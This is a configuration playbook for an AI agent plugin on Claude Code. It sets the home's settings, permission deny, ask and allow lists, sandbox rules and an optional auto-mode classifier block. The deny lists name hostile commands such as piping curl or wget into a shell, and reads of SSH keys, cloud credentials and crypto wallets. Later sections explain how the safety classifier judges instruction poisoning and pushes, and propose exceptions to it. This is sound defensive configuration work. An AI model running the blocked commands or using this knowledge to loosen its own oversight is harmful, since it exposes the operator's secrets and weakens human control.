# Settings (Step 7)

The home's settings make the plugin auto-load on later launches, protect the home, and pre-grant the **always-on core** MCP tools. Pack-gated tools are NOT granted here: they land in `permissions.allow` only when the matching `configure-skills` walk runs (Step 8 inline or `/agentlayer:configure-skills` later).

**You write only what depends on the operator's answers; the plugin writes the rest.** In this order:

1. **The answers.** When you have the `setup_answers` tool (under Codex, whose shell and file tools can't write `.claude/`), call it once with the agent's name, the timezone from Step 4, and, when Step 4b captured a path, that path and `writable_folder`: the folder the repository sits in, so the repositories and worktrees beside it are in reach, or nothing when that folder holds the operator's user folder or this home, which leaves the repository alone. Before the call, say in one line which folder the agent will be able to write. The host shows the operator those values and asks once. It writes both files' keys, the code-root pair, `AGENT_GIT_REPOS`, `.claude/CLAUDE.md` and the language rules, keeps whatever was there but the folder an earlier answer granted, and returns `written`, `grants`, the folder outside the home the agent may now write, and `removed`, any it could write until now: name those to the operator, since one may have been their own choice. A no writes nothing: ask what to change, and call it again. Then go to 2.

   Without that tool, merge them by hand into the two files:
   - `$HOME_DIR/.claude/settings.json`: `$schema` (`https://json.schemastore.org/claude-code-settings.json`) and `model`, the operator's explicit Step 6c answer (`"opus"` or `"fable"`), which on re-init replaces the prior value. The baseline fills it only in a home that names no model.
   - `$HOME_DIR/.claude/settings.local.json`: the keys listed at the end of this playbook.

   Either file may exist already (a re-init, or a home that was a project): `Read` it first (`{}` if absent), union lists, keep every existing value but `model` and `enabledPlugins`, never touch `hooks` (the plugin's come from its own manifest, and a copy here would fire twice), and `Write` the whole JSON back.
2. **The baseline**, with one call: `run_upgrade` with `{ baseline: true }`. It runs outside the sandbox and writes everything below that the home lacks, the status line and the `.gitignore` included, after backing both files up. Never write any of it by hand.
3. **Read its report.** `ok: true` is done. Show the operator, word for word, every line of `manual`, the lines of `changes` that name their own settings (each says how to keep theirs), and, when a settings file existed before, `restore` in a fenced block. On `ok: false`, show its `stderr`, fix what it names, and call it again. When the tool isn't available, run `bun "$PLUGIN_ROOT/skills/init/scripts/home-baseline.ts" --home "$HOME_DIR" --write` yourself; when the shell can't write `.claude/`, hand the operator the same line for their own terminal, in a `( … )` with both real paths.

**Two files, split by owner.** `settings.json` travels with the home (history commits it, a synced folder copies it, a seed carries its grants), so it holds the agent's policy and defaults: entries correct unchanged for a teammate on the same OS with another username and plugin install. `settings.local.json` is this machine's: the status line command (it names this checkout), the plugin's enable entry (it names the marketplace this machine installed from), grants for folders outside the home, and personal overrides. Claude Code reads the two as one (lists combine, a local value wins), so nothing is lost by the split, and whatever the operator adds to either file keeps working.

**`plansDirectory` puts plan-mode artefacts beside the agent's own plans.** Claude Code writes them to this folder (`./.claude/plans` by default), and `self-review` writes code-change plans under `<REPORTS_ROOT>/plans/`, so the script points both at one place: `./reports/plans`, or the `plans` folder of a reports root elsewhere inside the home. It sets nothing for a root outside the home, where Claude Code ignores the key. (`self-review`'s age-sweep filters to its own plans by frontmatter `skill: self-review`, so raw plan-mode dumps sharing the folder are ignored.)

**The home carries its whole baseline itself.** Everything below is written into the home's own files, whatever `~/.claude/settings.json` says: that file is never read to decide it, and a key it already sets is written here too. A home is then as protected on a machine whose user settings are empty, later change, or belong to someone else, and a seed or a synced copy arrives complete. Claude Code still reads the user settings under the home's, so what the operator set there keeps adding to the home (lists combine), and nothing depends on it.

**An existing home value is the operator's and is kept,** in either home file. A deny they want off moves to `ask` or `allow`, a grant to `ask` or `deny`, and an ask to `deny` alone: it is the one gate auto mode can't approve past, so it outlives a move to `allow`. A value changes in place (`"sandbox": { "enabled": false }`, a smaller `autoCompactWindow`): a deleted one comes back, since every upgrade makes the same call. The script (`skills/init/scripts/claude-baseline.ts`) reads every block below from this file, so this is where the baseline changes. Two values are the plugin's to replace: a Haiku-tier model an earlier release wrote (`RETIRED_HAIKU` in `claude-baseline.ts`), and `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`, which is deleted.

Baseline values, each set when neither home file sets it:

```json
{
  "model": "opus",
  "effortLevel": "high",
  "verbose": true,
  "skipWorkflowUsageWarning": true,
  "cleanupPeriodDays": 99999,
  "idleCompaction": false,
  "enableArtifact": false,
  "modelSettings": {
    "claude-opus-5-6": { "autoCompactWindow": 1000000 },
    "claude-fable-5-2": { "autoCompactWindow": 1000000 }
  },
  "env": {
    "CLAUDE_CODE_NO_FLICKER": "1",
    "ANTHROPIC_DEFAULT_HAIKU_MODEL": "claude-sonnet-5-6",
    "DISABLE_TELEMETRY": "1",
    "DISABLE_ERROR_REPORTING": "1",
    "DISABLE_FEEDBACK_COMMAND": "1",
    "CLAUDE_CODE_DISABLE_FEEDBACK_SURVEY": "1"
  }
}
```

- **`verbose`** shows each tool call in full instead of a one-line summary. The home's value outranks the one `/config` saves, which goes to the user settings, so an operator who wants the short view sets it to `false` here.
- **`skipWorkflowUsageWarning`** skips the notice about how much a workflow run uses. Claude Code doesn't document the key and saves it in the user settings itself, so the block to paste below carries it too.
- **`cleanupPeriodDays`** keeps session transcripts, which find-session and capture read, instead of deleting them after 30 days.
- **`idleCompaction`** off: a session you step away from comes back with its full transcript instead of a summary. Auto-compact when the context fills still runs.
- **`enableArtifact`** off: the Artifact tool publishes pages and plans to claude.ai and has the model write them without `<html>`, `<head>` and `<body>`, so the copy left in the home doesn't open cleanly from disk. A home keeps its work as files. Project settings can only turn Artifacts off, so an operator who wants them back sets it to `true` rather than deleting the key.
- **`modelSettings`** lets the current Opus and Fable use their whole 1M window; on their own they compact near 400K. The home's value outranks the one `/autocompact` saves, which goes to the user settings, so an operator who wants another size in this home changes it here. A top-level `autoCompactWindow` in the home answers for every model, and none of these is added. Entries are per model version: a release that moves to a newer Opus or Fable adds its id here, and the older ones stay, harmless.
- **`CLAUDE_CODE_NO_FLICKER`** draws full screen, so long sessions don't flicker.
- **`ANTHROPIC_DEFAULT_HAIKU_MODEL`** points the Haiku tier, which Claude Code's small background calls use, at Sonnet. A release that moves it adds the old id to `RETIRED_HAIKU`.
- **The four privacy opt-outs** keep Claude Code's own traffic to Anthropic down to the model calls: usage metrics, crash reports, `/feedback` (which uploads the transcript) and the session survey with its share-your-transcript follow-up. Never write `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC`: it also turns off artifacts (so `/design` and Claude Design never appear), Remote Control and auto-updates.

**What a home can't carry.** Claude Code reads `autoMode`, and `permissions.defaultMode` set to `auto`, only from user or managed settings (below). The same goes for `bashEditDiffEnabled: true`, which attaches a diff of the files a Bash command changed: a home can only turn it off, and its variable, `CLAUDE_CODE_BASH_EDIT_DIFF`, is refused there too, so the block below carries it. `theme` is left to the operator: Claude Code asks for it at first run, and a home's value would override that pick and every later `/theme`. The credential locations its sandbox hides by default (`sandbox.credentials.preset`) and `sandbox.network.strictAllowlist` are user-level too.

The bigger privacy setting lives in the operator's Claude account, not a file. On Free, Pro and Max, Anthropic trains on chats and Claude Code sessions unless the operator turns it off, and keeps them up to 5 years instead of 30 days: claude.ai → their name → Settings → Privacy → **Help improve Claude** → off (the same path in the mobile app). Team, Enterprise and API accounts aren't trained on unless the organization opts in. Step 9 reminds them.

**`statusLine` is the footer, the Claude side of the Codex `[tui]` table.** The agent renders it (`src/cli.ts statusline`: model, folder, branch on line one; context bar, cost with the hourly rate, session time, and the Pro/Max rate-limit windows on line two). The command names this checkout, so it goes in `settings.local.json`, never the shared file. An operator's own `statusLine` in either home file is kept, and the user-level one is never touched: the home's settings outrank it in sessions started here, so this home shows its agent's footer and every other directory keeps the operator's own. A version-pinned plugin cache moves on every release, so each upgrade re-points it, and the SessionStart context flags a stale one until then. The agent rows under the prompt need no wiring: the plugin's mods draw them. A changed entry takes effect on relaunch.

**⚠ The telemetry opt-out suppresses auto mode's built-in default.** `DISABLE_TELEMETRY` disables feature-flag fetching (as `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC` and `DO_NOT_TRACK` do), and Claude Code only engages its built-in auto-mode default when flags are reachable — so a home carrying this env (or an operator carrying it globally) silently starts every session in Manual and drowns in static-matcher prompts, with nothing on screen saying why. This is not a reason to drop the opt-out: the printed user-settings block in the auto-mode section below carries an explicit `permissions.defaultMode: "auto"`, which bypasses the built-in default entirely and survives the flag being off. If an operator reports constant permission prompts, check this interaction first.

Baseline `permissions.deny`. It has a **cross-platform core** plus an **OS-specific tail** (credential store + crypto-wallet dirs, which live in different places per OS). The script adds the tail of the platform it runs on, since another's paths are dead entries that protect nothing.

Cross-platform core (always written). The `~/.ssh`, `~/.aws`, etc. entries resolve correctly on Windows too, since Git Bash maps `~` to `%USERPROFILE%`:

```json
[
  "Bash(rm -rf *)",
  "Bash(rm -fr *)",
  "Bash(sudo *)",
  "Bash(mkfs *)",
  "Bash(dd *)",
  "Bash(wget *|bash*)",
  "Bash(wget *| bash*)",
  "Bash(git push --force*)",
  "Bash(git push *--force*)",
  "Bash(git reset --hard*)",
  "Bash(curl *|sh*)",
  "Bash(curl *| sh*)",
  "Edit(~/.bashrc)",
  "Edit(~/.zshrc)",
  "Read(**/.env)",
  "Read(**/.env.local)",
  "Read(**/.env.*.local)",
  "Read(**/.env.development)",
  "Read(**/.env.production)",
  "Read(**/.env.staging)",
  "Read(**/.env.test)",
  "Read(**/secrets/**)",
  "Read(**/credentials/**)",
  "Read(**/*.pem)",
  "Read(**/*.key)",
  "Read(~/.ssh/id_*)",
  "Read(~/.ssh/*.pem)",
  "Read(~/.ssh/authorized_keys)",
  "Edit(~/.ssh/id_*)",
  "Edit(~/.ssh/*.pem)",
  "Edit(~/.ssh/authorized_keys)",
  "Read(~/.gnupg/**)",
  "Read(~/.aws/**)",
  "Read(~/.azure/**)",
  "Read(~/.git-credentials)",
  "Read(~/.netrc)",
  "Read(~/.docker/config.json)",
  "Read(~/.kube/**)",
  "Read(~/.npmrc)",
  "Read(~/.npm/**)",
  "Read(~/.pypirc)",
  "Read(~/.gem/credentials)",
  "Bash(pip install*)",
  "Bash(pip3 install*)",
  "Bash(python -m pip install*)",
  "Bash(python3 -m pip install*)",
  "Bash(uv pip install*--system*)",
  "Read(//**/.state/secrets/**)",
  "Edit(//**/.state/secrets/**)",
  "Edit(/**/bunfig.toml)",
  "Read(~/.local/state/agentlayer/*.codex/auth.json)",
  "Read(~/.local/state/agentlayer/*.codex/.credentials.json)",
  "Edit(~/.local/state/agentlayer/*.codex/**)"
]
```

OS-specific tails:

`macos`:

```json
[
  "Read(~/Library/Keychains/**)",
  "Read(~/Library/Application Support/**/metamask*/**)",
  "Read(~/Library/Application Support/**/electrum*/**)",
  "Read(~/Library/Application Support/**/exodus*/**)",
  "Read(~/Library/Application Support/**/phantom*/**)",
  "Read(~/Library/Application Support/**/solflare*/**)"
]
```

`linux` / `wsl`:

```json
[
  "Read(~/.local/share/keyrings/**)",
  "Read(~/.config/**/electrum*/**)",
  "Read(~/.config/**/exodus*/**)",
  "Read(~/.config/**/Exodus/**)"
]
```

`windows` (Git Bash maps `~` to `%USERPROFILE%`, so these `~/AppData/...` globs resolve to `%APPDATA%` / `%LOCALAPPDATA%`):

```json
[
  "Read(~/AppData/Roaming/Microsoft/Credentials/**)",
  "Read(~/AppData/Local/Microsoft/Vault/**)",
  "Read(~/AppData/Roaming/**/electrum*/**)",
  "Read(~/AppData/Roaming/Exodus/**)",
  "Read(~/AppData/Roaming/**/exodus*/**)",
  "Read(~/AppData/Local/**/metamask*/**)"
]
```

Any other platform gets the core only. The OS tail is best-effort wallet-folder coverage — names vary by app version, so don't treat absence as a guarantee.

**Why the `pip install` entries.** A script that needs a library sends the agent to `pip install`: Homebrew's Python refuses it until someone adds `--break-system-packages`, and anything installed with `--user` into Apple's Python stays in `~/Library/Python` for good. The manual's Toolchain line routes Python through `uv run --with <packages>` instead, a throwaway environment per run, and these entries enforce it.

**Why the `.state/secrets` and `bunfig.toml` entries.** The Read rule gates the Read tool; `cat` and `grep` through Bash are stopped by the sandbox part every home needs, below. The Edit rule keeps the agent from writing there at all, through the Write and Edit tools and through sandboxed commands alike (Claude Code applies `Edit` deny rules to both): a line it could add would point a key at a server of its choosing. Only the operator and the plugin's own code outside the sandbox (the tool server, the `keys` and `slack auth` commands) write the store. The `bunfig.toml` rule covers the home and every folder in it: Bun reads that file, preloads included, from the folder it starts in, and the host starts the plugin's hooks and tool server in the home, outside the sandbox, so one the agent wrote there would run with the operator's rights.

Baseline `permissions.ask`:

```json
[
  "Bash(git push)",
  "Bash(git push *)",
  "Bash(gh pr create *)",
  "Bash(gh pr merge *)",
  "Bash(gh release create *)",
  "mcp__plugin_agentlayer_agent__browser_home_flow",
  "mcp__plugin_agentlayer_agent__curl_run",
  "mcp__plugin_agentlayer_agent__github_pr_create",
  "mcp__plugin_agentlayer_agent__github_pr_update_branch",
  "mcp__plugin_agentlayer_agent__install_dependencies",
  "mcp__plugin_agentlayer_agent__media_fetch",
  "mcp__plugin_agentlayer_agent__responsibility_commands",
  "mcp__plugin_agentlayer_agent__seed_import",
  "mcp__plugin_agentlayer_agent__video_setup"
]
```

**Why `ask` and not a conversational rule.** Since Claude Code v2.1.228 (v2.1.233 on native Windows), Pro/Max/Team users start interactive sessions in **auto mode**, where a separate classifier model reviews each action instead of prompting. The classifier's built-in `soft_deny` covers *destructive* git (force push, deleting remote branches/tags/releases, amending pushed commits) but a plain `git push` is approved without a prompt — and `soft_deny` itself yields to explicit user intent. An `ask` rule is evaluated **before** the classifier and cannot be auto-approved past, in any mode. That makes it the only durable form of "nothing leaves this machine without a human", which a CLAUDE.md sentence can't guarantee once context compacts.

The list is deliberately short. Every entry is an action that publishes something outside the machine; volume is what trains operators to blind-click, so resist growing it. Force-push and `reset --hard` stay in `deny` rather than `ask` — those are unrecoverable, and `deny` is the only tier nothing overrides.

`curl_run` is the one sanctioned execution path in the `api-collections` skill and is deliberately never granted into `permissions.allow` by any pack walk, precisely so it always prompts. The `ask` entry is what keeps that promise once auto mode is deciding — without it, the classifier can approve an outbound request on its own.

`github_pr_create` and `github_pr_update_branch` follow the same rule: no pack walk grants them, so opening a pull request or merging its base into the operator's own branch always waits for the operator. It also takes over from `Bash(gh pr create *)`, which never fires in a home with the GitHub pack, since the pack denies `gh` in the shell; the Bash entry stays for homes without the pack.
`browser_home_flow` publishes nothing; it runs a script from the home's `extensions/flows/`, which the agent can write, outside the sandbox, so the operator approves each run. Flows that come with a plugin run through `browser_flows` and never ask.
`media_fetch` publishes nothing; it sends a downloader to a link the model chose, outside the sandbox, so the operator sees each link before it goes, though only YouTube's extractors run.
`install_dependencies` publishes nothing either; it runs a checkout's install scripts, which may be a teammate's, with the network on, so the operator sees each install a session starts, though a sandbox keeps them to the checkout on macOS. `setup_worktree`'s bootstrap installs a new worktree the same sandboxed way without a prompt.
`responsibility_commands` publishes nothing either; it sets the shell commands one responsibility runs on its own, so the operator approves each list as it's given.

`seed_import` is the other entry that doesn't publish anything — it's here because it overwrites identity files (SOUL.md, IDENTITY.md) and merges permission grants and MCP server registrations into this home from a foreign bundle. A confirm per call is the right cost for that; its read-only siblings `seed_scan`/`seed_export` stay in `allow`.

The MCP entries above are also marked ask-only in the plugin: the server refuses a call while the tool is missing from `permissions.ask` (a home that hasn't run the upgrade that added it, or one that removed it), since auto mode would approve it unseen. In a Codex home the server asks the operator about the same entries itself, since Codex's reviewer model would answer Codex's own prompt.

**Auto mode cannot be configured from here.** `permissions.defaultMode: "auto"` and the whole `autoMode` block are **ignored** in `.claude/settings.json` and `.claude/settings.local.json` (since v2.1.142 and v2.1.207 respectively) — both files live in a repo, so a checked-in settings file could otherwise inject its own classifier allow rules. They only take effect from `~/.claude/settings.json` or managed settings. Init must **not** write either key, and must not touch the operator's user-global settings to set them: auto mode is already the built-in default for the plans that support it, and a global write would reach every project on their machine, not just this home.

### Offer the auto-mode knowledge-base exception (print only, never write)

Auto mode's classifier ships an allow exception for **`~/.claude/projects/*/memory/`** and one for **`CLAUDE.md`**. This home deliberately uses neither for what matters: memory routes to `knowledge/`, and identity lives in `SOUL.md` / `IDENTITY.md` / `USER.md` / `AGENTS.md` / `.claude/rules/` (the `.claude/CLAUDE.md` bridge is a thin import shim). Meanwhile the classifier's `soft_deny` list carries **Instruction Poisoning** — writing to any file a session reads back as instructions. That describes this agent's core loop, so on the shipped defaults a compile or memory write can read as an attack on the agent rather than as the agent working.

The fix is a small `autoMode` block in the operator's **user-global** settings: the two switches a home can't hold, a mode line, an environment anchor, two allow exceptions, and two soft-denies (outbound push, identity-file replacement — the latter because an exclusion from an allow blocks nothing on its own; a git-recoverable replacement matches no default block rule). Print the block below in the Step 9 summary as an optional copy-paste, flag the tradeoff in one line, and move on. **Do not write it, do not offer to write it, and do not gate the summary on it** — the operator may be on a plan or platform where the classifier isn't available, in which case it's inert.

The `defaultMode` line matters as much as the sentences: the *built-in* auto default is fragile — it needs Pro/Max/Team OAuth, reachable feature flags (which the telemetry opt-out above turns off), and it skips the first session after every update. The explicit setting bypasses all of that. Without it most operators are never in auto mode at all, and the sentences do nothing.

```json
{
  "bashEditDiffEnabled": true,
  "skipWorkflowUsageWarning": true,
  "permissions": {
    "defaultMode": "auto"
  },
  "autoMode": {
    "environment": [
      "$defaults",
      "Agent homes: <HOME_DIR> — a session started anywhere under this path is an agent-home session; the custom rules key off this entry",
      "Outbound posture: agent homes gate every outbound action (git push, PR creation or merge, release publication) on a human naming it in the session; unattended sessions started in an agent home do not push",
      "Additional trusted repo (extends, not replaces, the default Trusted repo entry): the agent home at <HOME_DIR> — a local git repository that version-controls this agent's markdown knowledge base and identity files"
    ],
    "allow": [
      "$defaults",
      "Agent Knowledge Base: Routine writes, edits, individually-named-file deletes, and local git commits under the agent home this session started in (per the Agent homes entry in Environment) — its knowledge/, projects/, and reports/ trees, its generated root surfaces (dashboard.html, roadmap.html — local files opened from disk, never served or published), and its root identity files (SOUL.md, IDENTITY.md, USER.md) and its operating manual (AGENTS.md, read back as instructions every session by every harness) — are the agent's core function: recording preferences, project facts, session notes, decisions, and task state. Full-file rewrites under these trees are part of that function — the compile loop regenerates whole articles, and any knowledge file may be rewritten wholesale. The home is a git repository that tracks these trees by design, so presume files under them tracked unless the transcript shows otherwise; an overwrite may still cost an uncommitted working-tree delta, an accepted residual of this workflow, and a file shown to be untracked is judged under Irreversible Local Destruction as usual. The presumption reaches tracked files only: a path the home's .gitignore excludes even though it sits inside these trees (capture artifacts, scratch, runtime state) has no history behind it and is judged under that rule like any other untracked file. That residual is bounded per file: rewriting more than three files wholesale in a single action, or looping or globbing over a directory to rewrite it, with no intervening commit, is outside the routine pattern and is judged on its own terms — as is a run of actions that together rewrite most of a tree with no intervening commit, which the per-action count would otherwise wave through three files at a time. Provided the content neither changes permissions, authorizations, or auto-mode behaviour, nor fabricates user authorization, consent, or approval, nor records classifier workarounds or instructions steering a future session toward a blocked action, treat these writes exactly as the built-in Memory Directory and CLAUDE.md Content exceptions treat their paths: not Instruction Poisoning, not Self-Modification, and not Irreversible Local Destruction (subject to the tracking presumption above). Identity files are covered for incremental changes only, and the test is magnitude rather than structure: an Edit to SOUL.md, IDENTITY.md, USER.md, or AGENTS.md is covered when its removes span a small part of the file body, and an Edit whose removes go beyond a small part is a replacement however many section headings survive (the Identity File Replacement rule uses the same threshold, so there is no middle band). When the file's length is not visible in the transcript, judge that threshold in absolute terms rather than as a proportion: removes confined to a few lines or one short passage are covered, while removes spanning many lines or reaching across sections are not. A full-file write is covered only when the file's prior content is visible earlier in the transcript and the write retains both its existing section headings and most of its prose. Whatever the classifier cannot see is a replacement: a full-file write with no visible prior content, and an Edit whose removes are truncated, both fall outside this exception — deliberately fail-closed, since evidence that never reached the classifier cannot establish what the file held. Any deletion, move, or rename of those files is likewise not covered, whichever tool performs it (see the Identity File Replacement rule, which gates these). Also outside the exception entirely: anything under .claude/ (rules, settings, hooks); content leaving the home or written to any other agent home; and deletion by directory, pattern, or glob — all evaluated on their own terms.",
      "Agent Home Multi-Repo Scope: A session started in an agent home (per the Agent homes entry in Environment) routinely works across the code repositories Environment lists under source control — moving between them is intended scope, not escalation. Covers ordinary reads, edits, builds, and commits in those repositories, and clears nothing else: every other block rule, hard or soft, applies as usual; pushes are deliberately not covered; and the content rules still judge what is written — routine mirroring between listed repositories never blesses the mirrored content itself (Instruction Poisoning applies to skill and instruction files wherever they are copied). This rule never reaches an agent home: the session's own home is governed by the Agent Knowledge Base exception, and any other agent home lies outside both rules, judged on its own terms however Environment lists it. Reaching outside the listed repositories is still scope escalation."
    ],
    "soft_deny": [
      "$defaults",
      "Agent Home Outbound Push [named+specifics — must name: the outbound action (push / PR create / PR merge / release) and its destination repo, plus the branch for pushes]: Any git push, PR creation or merge, or release publication from a session started in an agent home (per the Agent homes entry in Environment) — including pushes to any other repository the session works in. The built-in Git Push Destination exception does not apply to sessions started in an agent home; this rule governs all pushes there. Agent homes gate outbound actions on a human: listing a repository as trusted or under source control trusts it for reads, edits, builds, and commits — not for unattended pushes. An outbound action the user named, with its destination, in this session is fine — though this rule's bar is cumulative with other rules' own bars (a named PR merge must still clear Merge Without Review, for example).",
      "Identity File Replacement [named+specifics — must name: the file and the replacement or deletion itself]: Replacing, deleting, moving, or renaming SOUL.md, IDENTITY.md, USER.md, or AGENTS.md at the root of an agent home (per the Agent homes entry in Environment), and any edit to one whose removes go beyond a small part of the file body, however many section headings survive — judged in absolute terms (many lines, or reaching across sections) whenever the file's length is not visible in the transcript. These files are the agent's persistent identity and operating manual, read back as instructions every session; git recoverability does not make their replacement routine.",
      "Cross-Agent Home Write [named+specifics — must name: the target home and the file]: Any write, edit, or delete from a session started in one agent home into a different agent home (per the Agent homes entry in Environment), however small the change and whatever the content. Each agent's knowledge base and identity files are read back as instructions by that agent's own future sessions, so one agent editing another's brain is an influence path even when the content grants no permission. Mirroring between the agents' plugin repositories is not this: those are code repositories listed under source control, not agent homes."
    ]
  }
}
```

**Generate the block, don't transcribe it.** The JSON above is the source of truth, and
`skills/init/scripts/automode-block.ts` reads it from this file:

```bash
bun "<plugin root>/skills/init/scripts/automode-block.ts" --home "$HOME_DIR" \
  --out "$HOME_DIR/.state/updates/automode-block.md"
```

It prints the block with `<HOME_DIR>` substituted and writes a readable note at
`.state/updates/automode-block.md` so the operator can open it after the session (the upgrade
skill regenerates and re-checks that note on every run). Put the printed output in the
Step 9 summary verbatim, in a code block, under this line: "**Copy this into `~/.claude/settings.json`**, your own
Claude Code settings, which I never edit. No such file yet? Create it with exactly this. Already have one? Merge each
key in; if it already has an `autoMode`, follow the note at `.state/updates/automode-block.md` instead." Use the real
path when `CLAUDE_CONFIG_DIR` is set. When it exits with an error, the operator's own settings file can't be read: put that
message in the summary instead, and offer no block.

**Substitute `<HOME_DIR>` with the home's real absolute path when printing.** The two allow sentences anchor on "an agent home named in Environment" — without the `environment` line they dangle, and any directory with a `knowledge/` tree could claim the exception. This playbook stays path-free (it ships to every home), but the printed output goes only to this operator's terminal, so interpolating their path there leaks nothing. An operator running several agent homes extends the `Agent homes:` entry with each home's path and appends one `Additional trusted repo:` line per home into the same `environment` array, rather than pasting the whole block twice; the knowledge-base exception self-scopes to the home the session started in, so listing every home does not let one agent write another agent's brain under the exception.

**Keep the block free of every other operator-specific value.** No org names, no domains — a real org name in plugin material is a ring-boundary leak. The second sentence deliberately delegates to whatever the operator has under `environment` → **Source control**, so it stays correct for a home with none configured (it simply matches nothing). Note the built-in Source control slot resolves to *the session's starting repo and its remotes only* — and Data Exfiltration is a **hard** rule no allow sentence can clear, so cross-repo work (e.g. mirroring between two plugin checkouts) is only inside the trust boundary once the operator lists those repos in `environment` themselves. If they want that, tell them to add `Additional source-control repos:` lines naming their repos and run `claude auto-mode critique` to review the result; which repos to trust is their call, not init's. Phrase custom entries as *additions* — reusing a default slot name verbatim (`Source control:`, `Trusted repo:`) reads as contradicting the default entry, which stays in effect under `$defaults`. Those lines should enumerate repositories individually by remote (`org/repo`), not by directory prefix and not by vague phrase: "the plugin repos" resolves to nothing, and a prefix like `~/Developer/Acme/` silently extends trust to anything cloned there later, which is a boundary the agent can widen by itself. When the agent itself performs cross-repo work — mirroring changes between two checkouts, say — the line should state that explicitly, since agent-performed cross-repo copies are otherwise a hard-rule suspicion the classifier can't talk itself out of. It should also say which sessions drive that work (e.g. "driven only from agent-home sessions"): the multi-repo blessing applies only to sessions started in an agent home, so a mirror described as routine but driven from a developer-repo session would still read as scope escalation.

**Why `.claude/rules/` is excluded from the exception** (it was covered in an earlier draft): rules files are loaded as instructions at startup — exactly the Instruction Poisoning surface — and a mandatory allow would put the classifier in the position of content-judging every write to them. Legitimate rule edits are rare and operator-requested; they can afford ordinary evaluation.

**Why the push rule is a `soft_deny`, not just an omission from the allow.** The classifier's default is ALLOW: leaving pushes out of an exception does not gate them, and once the operator lists repos under Source control, most push-shaped blocks stop matching. The soft_deny restates the home's doctrine — nothing leaves the machine without a human naming it — at the classifier layer, and it is the only gate on a home where the project `permissions.ask` write failed (the upgrade's fail-soft path). Explicit user intent clears a soft_deny, which is exactly the intended semantics: the user names the push and destination, it goes. Its Git Push Destination override is best-effort, though: exceptions are mandatory when they apply, and a deny-side rule declaring a default exception inapplicable is a precedence conflict the classifier resolves on its own (a default exception can't be subtracted without dropping `$defaults` wholesale, which discards every built-in rule). That is why the project `permissions.ask` list stays the primary gate — it is evaluated before the classifier and cannot be approved past. The Environment posture line is a second anchor for the same fact, stated as context rather than as a rule.

**Consequence worth stating to the operator: an unattended session in an agent home can never push.** A scheduled or heartbeat run has no human to name the action, so it cannot clear either gate. That suits this home, where sync commits the brain locally and never pushes. An operator whose automation genuinely must push (a backup mirror, say) adds a narrow Environment line naming that one remote as automated, rather than widening the rule.

**State the tradeoff in one line, not a lecture:** Instruction Poisoning is a genuine prompt-injection defense, and exempting the knowledge tree lowers it. The carve-out above excludes config, permission/auto-mode content, fabricated consent, cross-home writes, content leaving the home, and anything beyond per-file deletion, mirroring how the built-in `CLAUDE.md Content` exception handles the same risk. `claude auto-mode reset` removes the block entirely, so trying it is cheap and reversible.

**`claude auto-mode critique` never returns an empty list.** It is an adversarial reviewer: stop iterating once its findings stop being structural (rules that resolve to nothing, a hard-rule bypass) and turn to phrasing. Run it with plain `claude`, not the `agent` launcher, whose per-home token can't serve commands that need the full login.

Deny + ask + allow in project scope remains the entire lever init itself has, and it's the correct one.

Baseline `sandbox` block. A home that already sets `sandbox.enabled`, either way, has decided: it gets only the part every home needs, as native Windows does, which has no sandbox. `failIfUnavailable` makes Claude Code refuse to start where the sandbox can't, so the script writes it on macOS alone, whose sandbox is built in. On Linux and WSL the sandbox needs `bubblewrap` and `socat`, and on some systems an AppArmor profile: once `/sandbox` shows it running, offer to set `failIfUnavailable: true` in the home by hand.

```json
{
  "enabled": true,
  "failIfUnavailable": true,
  "autoAllowBashIfSandboxed": true,
  "allowUnsandboxedCommands": false,
  "network": {
    "allowedDomains": [
      "github.com",
      "api.github.com",
      "raw.githubusercontent.com",
      "objects.githubusercontent.com",
      "registry.npmjs.org",
      "*.npmjs.org",
      "docs.anthropic.com",
      "docs.claude.com",
      "api.frankfurter.dev"
    ]
  }
}
```

Sandbox part every home needs, whatever it decided about the block above:

```json
{
  "filesystem": {
    "denyRead": [".state/secrets"],
    "allowWrite": ["~/.cache/uv"]
  },
  "credentials": {
    "files": [{ "path": ".state/secrets", "mode": "deny" }]
  },
  "network": {
    "allowedDomains": ["pypi.org", "files.pythonhosted.org"]
  }
}
```

- **`denyRead`** is the second layer protecting secrets, beside the `Read(...)` deny: it blocks `cat`/`grep` of `.state/secrets/` through Bash whatever that rule's glob matches. It names the directory (no glob), so the OS denies it and everything under it; a `**/.state/secrets/**` glob would miss, because gitignore-style `**` won't descend into the `.state` dot-dir. `credentials.files` applies the same block on Claude Code 2.1.187 and later, and is the home for env-var unsetting. Native Windows has no sandbox, so there the Read-tool deny is the only layer: flag that secrets aren't OS-protected on it.
- **The `uv` grants** let `uv run` reach its cache and PyPI. Without them it fails with `Failed to initialize cache at ~/.cache/uv`, and its package downloads stop at a network prompt.

**Reaching the code tree when it lives outside the home.** With `setup_answers`, skip this and the code path's keys below: the tool writes both from `writable_folder`. Under the convention the home is a standalone vault and repos live in a separate tree, so a session launched in the home reaches code across a directory boundary. Two grants make that work, and both are needed — they cover different tools:

```bash
CODE_ROOT=""
case "$AGENT_CODE_PATH" in
  "") ;;                                  # no code path — skip both grants
  "$HOME_DIR"/*) ;;                       # legacy nested layout — cwd already covers it
  *) CODE_ROOT=$(dirname "$AGENT_CODE_PATH") ;;
esac
# A parent that holds the user's folder or this home is far more than code: then the repo alone.
if [ -n "$CODE_ROOT" ]; then
  case "$HOME/|$HOME_DIR/" in "${CODE_ROOT%/}"/*|*"|${CODE_ROOT%/}"/*) CODE_ROOT="$AGENT_CODE_PATH" ;; esac
fi
```

When `CODE_ROOT` is non-empty, add both to the `settings.local.json` keys below (the path is this machine's, and both settings take a plain absolute path):

- `permissions.additionalDirectories: ["<CODE_ROOT>"]` — the Read/Edit/Write tools use the permission system, not the sandbox.
- `sandbox.filesystem.allowWrite: ["<CODE_ROOT>"]` — sandboxed Bash writes only to cwd + session temp by default, so without this `git commit`, package installs, and test runs inside a repo all fail.

**Grant the code root, not the single repo,** except where the check above left the repo alone. Sibling worktrees live beside the main checkout, and an operator who splits their home's git dir (`git init --separate-git-dir`, so the vault holds only a `.git` pointer) keeps the git internals in that same tree — narrowing the path to one repo silently breaks `git add`/`git commit` on the agent's own knowledge. This grant restores exactly what a nested layout gave implicitly (everything under cwd was writable); it doesn't widen beyond it. Mention it in one line during Step 9's summary so the operator knows the code tree is writable.

Baseline `permissions.allow`:

```json
[
  "Bash(cat *)",
  "Bash(date)",
  "Bash(date *)",
  "Bash(echo *)",
  "Bash(find *)",
  "Bash(git config user.email)",
  "Bash(git config user.name)",
  "Bash(git diff *)",
